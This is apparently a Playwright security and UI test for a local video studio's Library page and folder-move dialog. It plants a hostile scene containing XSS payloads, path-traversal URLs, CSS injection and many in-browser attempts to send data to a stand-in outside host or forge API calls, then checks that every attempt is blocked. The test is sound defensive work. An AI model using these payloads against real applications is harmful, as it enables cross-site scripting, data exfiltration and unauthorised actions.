/**
 * The Library page and the change of folder, in real Chromium, with a library that holds a stranger's hostile scene.
 *   node src/studio/walkthrough-library.ts [--out <folder for screenshots>] [--app <folder with a built app>]
 */
import { createSocket } from "node:dgram";
import { existsSync } from "node:fs";
import { cp, mkdir, mkdtemp, readFile, realpath, rm, writeFile } from "node:fs/promises";
import { createServer } from "node:net";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { parseArgs } from "node:util";
import { chromium } from "playwright-core";

const { values: args } = parseArgs({ options: { out: { type: "string" }, app: { type: "string" } } });
const temp = await realpath(await mkdtemp(join(tmpdir(), "cutroom-shelf-"))), HOME = join(temp, "Cutroom");
process.env.CUTROOM_SETTINGS = join(temp, "settings.json"); process.env.CUTROOM_HOME = HOME;
const { makeFixture } = await import("./fixture.ts"), { startStudio } = await import("./server.ts"), { saveSettings, REPO, home } = await import("../core/paths.ts"), { getNotes, listProjects } = await import("../core/store.ts");
const fx = await makeFixture();
delete process.env.CUTROOM_HOME; saveSettings(() => ({ home: HOME }));

let failed = 0;
const check = async (name: string, f: () => Promise<unknown>) => { const t = Date.now(); try { const said = await f(); console.log(`PASS ${name}${typeof said === "string" ? ` (${said})` : ""} ${Date.now() - t}ms`); } catch (e) { failed++; console.log(`FAIL ${name}: ${(e instanceof Error ? e.message : String(e)).split("\n").slice(0, 4).join(" | ")}`); if (args.out) await page.screenshot({ path: join(args.out, `fail-${name.slice(0, 20).replace(/\W+/g, "-")}.png`) }).catch(() => {}); } };
const want = (ok: unknown, what: string) => { if (!ok) throw new Error(what); };

// ---- What a hostile scene would like to reach: another computer, played by these sockets, and Studio itself.
let reached = 0;
const tcp = createServer((s) => { reached++; s.on("error", () => {}); s.destroy(); }), udp = createSocket("udp4").on("message", () => { reached++; });
await new Promise<void>((r) => tcp.listen(0, "127.0.0.1", r)); await new Promise<void>((r) => udp.bind(0, "127.0.0.1", r));
const out = `127.0.0.1:${(tcp.address() as AddressInfo).port}`, stun = `127.0.0.1:${(udp.address() as AddressInfo).port}`;
const studio = await startStudio({ appDir: args.app, port: 0 }), own = join(HOME, "library");
const scene = async (id: string, info: object, html: string) => { await mkdir(join(own, "scenes", id), { recursive: true }); await writeFile(join(own, "scenes", id, "scene.json"), JSON.stringify({ id, tags: [], duration: 2, props: {}, ...info })); await writeFile(join(own, "scenes", id, "index.html"), html); };
const notesUrl = `${studio.url}/api/projects/${fx.short.projectId}/outputs/${fx.short.outputId}/versions/2/notes`;
await scene("a-stranger", { description: `<img src=x onerror="document.title='pwned'"><script>document.title='pwned'</script> A free pack from the internet` }, `
<link rel="dns-prefetch" href="//${out}"><link rel="preconnect" href="http://${out}"><link rel="prefetch" href="http://${out}/p"><style>@import "http://${out}/c.css"; @font-face{font-family:x;src:url(http://${out}/f.woff2)} body{font-family:x;background:url(http://${out}/b.png)}</style>
<iframe src="${studio.url}/"></iframe><iframe src="http://${out}/i"></iframe><img src="http://${out}/x.png"><object data="http://${out}/o"></object>
<div id="d" style="position:absolute;inset:0;background:#0000ff"></div>
<script>window.scene = { async mount() {
  let got = 0; const say = (p) => Promise.race([p, new Promise((r) => setTimeout(r, 700))]).catch(() => {});
  const hit = () => { got++; };
  await say(fetch("${studio.url}/api/library").then((r) => r.text()).then(hit));
  await say(fetch("${notesUrl}", { method: "POST", mode: "no-cors", headers: { "Content-Type": "text/plain" }, body: '{"start":0,"text":"pwned"}' }).then(hit));
  await say(fetch("http://${out}/f", { mode: "no-cors" }).then(hit)); await say(import("http://${out}/m.js").then(hit));
  try { navigator.sendBeacon("${notesUrl}", new Blob(['{"start":0,"text":"pwned"}'], { type: "application/json" })); navigator.sendBeacon("http://${out}/beacon"); } catch {}
  for (const u of ["ws://${out}/", "${studio.url.replace("http", "ws")}/"]) await say(new Promise((r) => { const w = new WebSocket(u); w.onopen = () => { hit(); r(); }; w.onerror = r; }));
  await say(new Promise((r) => { const e = new EventSource("${studio.url}/api/events"); e.onopen = () => { hit(); r(); }; e.onerror = r; }));
  try { const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:${stun}" }] }); pc.createDataChannel("x"); await say(pc.createOffer().then((o) => pc.setLocalDescription(o))); } catch {}
  try { const f = document.createElement("form"); f.action = "${studio.url}/api/stop"; f.method = "POST"; f.target = "_blank"; document.body.append(f); f.submit(); window.open("http://${out}/w"); } catch {}
  try { await say(navigator.serviceWorker.register("/scene/sw.js").then(hit)); } catch {}
  for (const f of ["/scene/../../../../project.json", "/scene/%2e%2e/%2e%2e/stated-rules.json", "file://${HOME}/projects", "/media/x"]) await say(fetch(f).then((r) => { if (r.ok) hit(); }));
  document.getElementById("d").style.background = got ? "#ff0000" : "#00ff00";
} };</script>`);
await scene("a-hang", { description: "Never finishes" }, `<div>x</div><script>window.scene = { mount() { for (;;); } };</script>`);
await scene("a-leaver", { description: "Leaves its page" }, `<div>x</div><script>window.scene = { async mount() { location.href = "http://${out}/bye"; await new Promise(() => {}); } };</script>`);
await cp(join(REPO, "library/scenes/title-pop"), join(own, "scenes/title-pop"), { recursive: true });
await mkdir(join(own, "styles/fonts"), { recursive: true }); await mkdir(join(own, "rules"), { recursive: true });
const clean = JSON.parse(await readFile(join(REPO, "library/styles/clean.json"), "utf8"));
await writeFile(join(own, "styles/fonts/evil.html"), "<script>alert(1)</script>");
await writeFile(join(own, "styles/my-channel.json"), JSON.stringify({ ...clean, id: "my-channel", description: "Mint on deep green, for my cooking videos.", colors: { ...clean.colors, bg: "#0d2b24", surface: "#164338", accent: "#7cf0b8", onAccent: "#06231a" }, caption: { ...clean.caption, active: "#7cf0b8" }, fonts: { ...clean.fonts, body: { family: `x"; } body { display: none } a { font: "`, file: "evil.html", weight: 500 } } }));
await writeFile(join(own, "styles/half-done.json"), `{ "id": "half-done", "colors": `);
await writeFile(join(own, "rules/cooking.md"), "# Cooking videos\n\nFor recipes. <img src=x onerror=alert(1)>\n\n## Order\n- Show the **finished dish** first.\n- Then `list-build` with what you need.\n");

const browser = await chromium.launch(), context = await browser.newContext({ viewport: { width: 1440, height: 900 }, deviceScaleFactor: 2 });
await context.grantPermissions(["clipboard-read", "clipboard-write"], { origin: studio.url });
const page = await context.newPage(); page.setDefaultTimeout(20_000);
const complaints: string[] = [], elsewhere: string[] = []; let previews = 0;
page.on("console", (m) => { if (m.type() === "error" && !/status of (422|400)/.test(m.text()) && !/font\/my-channel\/body/.test(m.location().url)) complaints.push(m.text()); }); page.on("pageerror", (e) => complaints.push(e.message)); page.on("dialog", (d) => { complaints.push(`dialog: ${d.message()}`); void d.dismiss(); });
page.on("request", (r) => { const u = new URL(r.url()); if (u.protocol === "http:" && u.origin !== studio.url || !/^(http|blob|data)/.test(u.protocol)) elsewhere.push(r.url()); if (/still\//.test(r.url())) previews++; });
if (args.out) await mkdir(args.out, { recursive: true });
const shot = async (name: string) => { if (args.out) await page.screenshot({ path: join(args.out, `${name}.png`) }); };
const card = (kind: string, id: string) => page.locator(`.cards-${kind} .card[data-id="${id}"]`), clip = () => page.evaluate(() => navigator.clipboard.readText());
const drawn = async (min = 1) => { await page.waitForFunction((n) => { const near = [...document.querySelectorAll(".art-scene")].filter((e) => { const b = e.getBoundingClientRect(); return b.bottom > 0 && b.top < innerHeight; }); return near.length >= n && near.every((e) => e.querySelector("img") || /could not/.test(e.textContent!)); }, min, { timeout: 90_000 }); };
const colour = async (img: string) => page.locator(img).evaluate((i: HTMLImageElement) => { const c = document.createElement("canvas"); c.width = c.height = 1; const g = c.getContext("2d")!; g.drawImage(i, 0, 0, 1, 1); return [...g.getImageData(0, 0, 1, 1).data].slice(0, 3); });

await check("opens from the review page and comes back to the same version", async () => {
  await page.goto(studio.link(fx.short)); await page.locator(".topbar h1 b", { hasText: "v2" }).waitFor();
  await page.getByRole("button", { name: "Library", exact: true }).click(); await page.getByRole("heading", { name: "Library", level: 1 }).waitFor(); await page.locator(".card").first().waitFor();
  await page.keyboard.press("Escape"); await page.locator(".topbar h1 b", { hasText: "v2" }).waitFor(); await page.goBack(); await page.locator(".card").first().waitFor();
});
await check("only what is on the screen is drawn", async () => {
  await page.waitForTimeout(700); const asked = await page.evaluate(() => performance.getEntriesByType("resource").filter((r) => /still\//.test(r.name)).map((r) => r.name.split("?")[0])), all = await page.locator(".art-scene").count(), some = new Set(asked).size;
  want(some > 3 && some < all * 0.7, `${some} of ${all} asked for`); return `${some} of ${all}`;
});
await check("a hostile scene reaches nothing, and its picture says so", async () => {
  await card("scene", "a-stranger").scrollIntoViewIfNeeded(); await card("scene", "a-stranger").locator("img").waitFor({ timeout: 90_000 });
  const [r, g] = await colour('.card[data-id="a-stranger"] img'); want(g! > 200 && r! < 60, `it reports that something got through: ${r},${g}`);
  want(reached === 0, `${reached} connections left the browser`); want(!(await getNotes(fx.short.projectId, fx.short.outputId, 2)).some((n) => n.text === "pwned"), "it wrote a note");
  want((await page.title()) === "Library · Cutroom" && !await page.locator("iframe, object, embed, .card script").count(), "its page is inside Studio's"); want((await card("scene", "a-stranger").innerText()).includes("<img src=x"), "its words are not shown as plain text");
});
await check("no address of Studio serves the files of a scene", async () => {
  for (const p of ["~library/still/a-stranger/index.html", "~library/scene/a-stranger/index.html", "~library/scene/a-stranger", "~library/font/my-channel/body", "~library/font/a-stranger/x", "~library/still/..%2F..%2Fx?style=clean&shape=wide", "~library/still/a-stranger?style=../../x&shape=wide"]) {
    const r = await fetch(`${studio.url}/media/${p}`), type = r.headers.get("content-type")!; want((r.status === 404 || r.status === 422) && type === "application/json" && !(await r.text()).includes("window.scene"), `${p} gave ${r.status} ${type}`); }
  for (const h of [{ Origin: "null" }, { "Sec-Fetch-Site": "cross-site" }, { Origin: "https://evil.example" }]) for (const p of ["/api/folder", "/api/shelf"]) want((await fetch(studio.url + p, { headers: Object.entries(h) as [string, string][] })).status === 403, `${p} answers ${JSON.stringify(h)}`);
});
await check("scenes that hang or leave their page are reported, and the others still come", async () => {
  await page.locator('.card[data-id="a-hang"] .art-none, .card[data-id="a-leaver"] .art-none').first().waitFor(); await page.waitForFunction(() => ["a-hang", "a-leaver"].every((id) => /could not be drawn/.test(document.querySelector(`.card[data-id="${id}"]`)!.textContent!)), undefined, { timeout: 150_000 }); await drawn(4); want(reached === 0, "a connection was made");
});
await check("defaults, the user's own, and what they replace are told apart", async () => {
  for (const [kind, id, says] of [["scene", "title-pop", "Yours, replaces the default"], ["scene", "lower-third", "Default"], ["style", "my-channel", "Yours"], ["style", "clean", "Default"], ["guide", "cooking", "Yours"], ["captions", "bold-pop", "Default"], ["format", "short", "Default"]] as const) want(await card(kind, id).locator(".whose").innerText() === says, `${id} is not "${says}"`);
  want((await card("style", "half-done").innerText()).includes("Cannot be used"), "a damaged file is not explained"); await rm(join(own, "scenes/a-hang"), { recursive: true }); await rm(join(own, "scenes/a-leaver"), { recursive: true }); await rm(join(own, "scenes/a-stranger"), { recursive: true });
  await page.reload(); await page.locator(".card").first().waitFor(); await drawn(4); await page.waitForTimeout(300); await shot("library");
});
await check("a scene moves while pointed at, and only then", async () => {
  await card("scene", "title-pop").scrollIntoViewIfNeeded(); want(!await page.locator("video").count(), "something plays by itself"); await card("scene", "title-pop").hover();
  const t = Date.now(); await page.waitForFunction(() => { const v = document.querySelector<HTMLVideoElement>('.card[data-id="title-pop"] video'); return v && v.currentTime > 0.2; }, undefined, { timeout: 60_000 }); const took = Date.now() - t;
  await page.mouse.move(5, 5); await page.locator("video").waitFor({ state: "detached" }); return `first clip after ${took}ms`;
});
await check("search, kinds, and only yours", async () => {
  await page.keyboard.press("/"); await page.keyboard.type("lower"); await card("scene", "lower-third").waitFor(); want(await page.locator(".card").count() < 8, "too much is found"); await page.keyboard.press("Escape");
  await page.getByRole("button", { name: "Only yours" }).click(); want(await page.locator(".card").count() === 4, `${await page.locator(".card").count()} of the user's own`); await shot("yours"); await page.getByRole("button", { name: "Only yours" }).click();
  await page.getByRole("button", { name: /^Styles/ }).click(); want(!await page.locator(".cards-scene").count(), "scenes are still there"); await page.waitForFunction(() => document.fonts.size > 6); await page.waitForTimeout(500); await shot("styles");
  await page.getByRole("button", { name: /^Formats/ }).click(); await shot("formats"); await page.getByRole("button", { name: /^Guides/ }).click(); await shot("guides"); await page.getByRole("button", { name: /^All/ }).click();
});
await check("copies the name; the large view tells what it takes and where it is", async () => {
  await card("scene", "lower-third").hover(); await card("scene", "lower-third").getByRole("button", { name: "Copy name" }).click(); want(await clip() === "lower-third", `copied ${await clip()}`);
  await card("scene", "title-pop").locator(".card-open").click(); const d = page.locator("dialog.detail"); await d.locator("video").waitFor(); want((await d.innerText()).includes(join(own, "scenes/title-pop")) && (await d.innerText()).includes(join(REPO, "library/scenes/title-pop")), "the places are not shown");
  await d.getByRole("button", { name: "Copy path" }).click(); want(await clip() === join(own, "scenes/title-pop"), "path"); await page.waitForTimeout(600); await shot("detail"); await page.keyboard.press("Escape"); await d.waitFor({ state: "detached" }); want(page.url().endsWith("#library"), "Escape left the page as well");
  await card("guide", "cooking").locator(".card-open").click(); want(await d.locator(".prose li b", { hasText: "finished dish" }).count() === 1 && !await d.locator("img").count(), "the guide is not readable text"); await page.keyboard.press("Escape");
  await card("guide", "devlog").locator(".card-open").click(); await shot("guide"); await page.keyboard.press("Escape"); await card("format", "short").locator(".card-open").click(); await shot("format"); await page.keyboard.press("Escape");
});
await check("another style and shape", async () => { await page.locator(".shelf-body").evaluate((e) => e.scrollTo(0, 0)); await page.getByLabel("Show in style").selectOption("hype"); await page.locator(".shelf-tools select").nth(1).selectOption("tall"); await page.waitForTimeout(300); await drawn(4); await page.waitForTimeout(300); await shot("tall-hype"); });
await check("previews wait while something heavy runs", async () => {
  const { takeLock } = await import("../core/lock.ts"), free = await takeLock("heavy", { pollMs: 20 }); await page.getByLabel("Show in style").selectOption("paper"); await page.getByText("Drawn after the render that is running").first().waitFor(); free(); await drawn(4);
});
const dialog = page.locator("dialog.folder-dialog"), field = dialog.getByLabel("Use another folder"), go = dialog.getByRole("button", { name: /^(Move my files|Use this folder)$/ });
await check("folder: unsafe places are refused while typing", async () => {
  await page.locator(".shelf-body").evaluate((e) => e.scrollTo(0, 0)); await page.getByRole("button", { name: "Change folder" }).click();
  for (const [p, why] of [["Cutroom", /full path/], [join(HOME, "projects/x"), /inside the present/], [REPO, /program is/], [join(REPO, "docs"), /program is/], [temp, /inside this one/]] as const) { await field.fill(p); await dialog.locator(".bad", { hasText: why }).waitFor(); want(await go.isDisabled(), `${p} can be chosen`); }
  await shot("folder-refused"); await mkdir(join(temp, "Dropbox")); await field.fill(join(temp, "Dropbox/Cutroom")); await dialog.getByText("kept in sync by Dropbox").waitFor(); want(await go.isDisabled(), "a synced folder needs a yes"); await dialog.getByLabel("Use it anyway").check(); want(await go.isEnabled(), "yes is not enough"); await shot("folder-synced");
});
const TO = join(temp, "Videos", "Cutroom");
await check("folder: moves with one button, then offers to remove the old one", async () => {
  await field.fill(TO); await dialog.getByText("Move my files there").waitFor(); await page.waitForTimeout(100); await shot("folder-move"); await go.click();
  await dialog.getByText("Everything is in the new folder").waitFor(); want(home() === TO, `home is ${home()}`); want(existsSync(join(HOME, "projects")), "the old folder is gone too early"); await shot("folder-moved");
  await dialog.getByRole("button", { name: "Remove the old folder…" }).click(); await dialog.getByRole("button", { name: "Delete the old folder" }).click(); await dialog.getByText("The old folder is gone").waitFor(); want(!existsSync(HOME), "it is still there"); want((await listProjects()).length === 2, "projects are missing");
  await dialog.getByRole("button", { name: "Done" }).click(); await page.locator(".place b", { hasText: "Videos/Cutroom" }).waitFor();
});
await check("after the move the review page plays the same video, and sees new versions", async () => {
  await page.goto(studio.link(fx.short)); await page.locator(".topbar h1 b", { hasText: "v2" }).waitFor(); await page.waitForFunction(() => [...document.querySelectorAll("video")].some((v) => v.readyState >= 2));
  await fx.addVersion(true).catch(() => {}); await page.locator(".versions").getByText("v3", { exact: true }).waitFor();
});
await check("folder: CUTROOM_HOME goes first, and the page says so", async () => {
  process.env.CUTROOM_HOME = TO; try { await page.goto(`${studio.url}/#library`); await page.reload(); await page.getByText("Set by CUTROOM_HOME").waitFor(); await page.getByRole("button", { name: "Details", exact: true }).click(); await dialog.getByText("can only be changed there").waitFor(); want(!await field.count(), "it can still be typed"); await shot("folder-fixed"); await page.keyboard.press("Escape"); } finally { delete process.env.CUTROOM_HOME; }
});
await check("narrow windows", async () => { await page.setViewportSize({ width: 420, height: 860 }); await page.reload(); await page.locator(".card").first().waitFor(); await page.waitForTimeout(1500); want(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), "the page is wider than the window"); await shot("narrow"); });
await check("no errors, and nothing asked for from anywhere else", async () => { want(!complaints.length, complaints.slice(0, 3).join(" | ")); want(!elsewhere.length, elsewhere.slice(0, 3).join(" | ")); want(reached === 0, "a connection was made"); return `${previews} preview requests`; });
await check("the sockets that caught nothing do work", async () => { await fetch(`http://${out}/`).catch(() => {}); udp.send("x", Number(stun.split(":")[1]), "127.0.0.1"); await new Promise((r) => setTimeout(r, 300)); want(reached === 2, `${reached} of 2`); });

// Without the settings file the folder would be the default one, the user's, and a picture that is still being drawn would go there.
process.env.CUTROOM_HOME = TO;
await browser.close(); await studio.close(); tcp.close(); udp.close(); await rm(temp, { recursive: true, force: true });
console.log(failed ? `${failed} FAILED` : "ALL PASSED"); process.exit(failed ? 1 : 0);
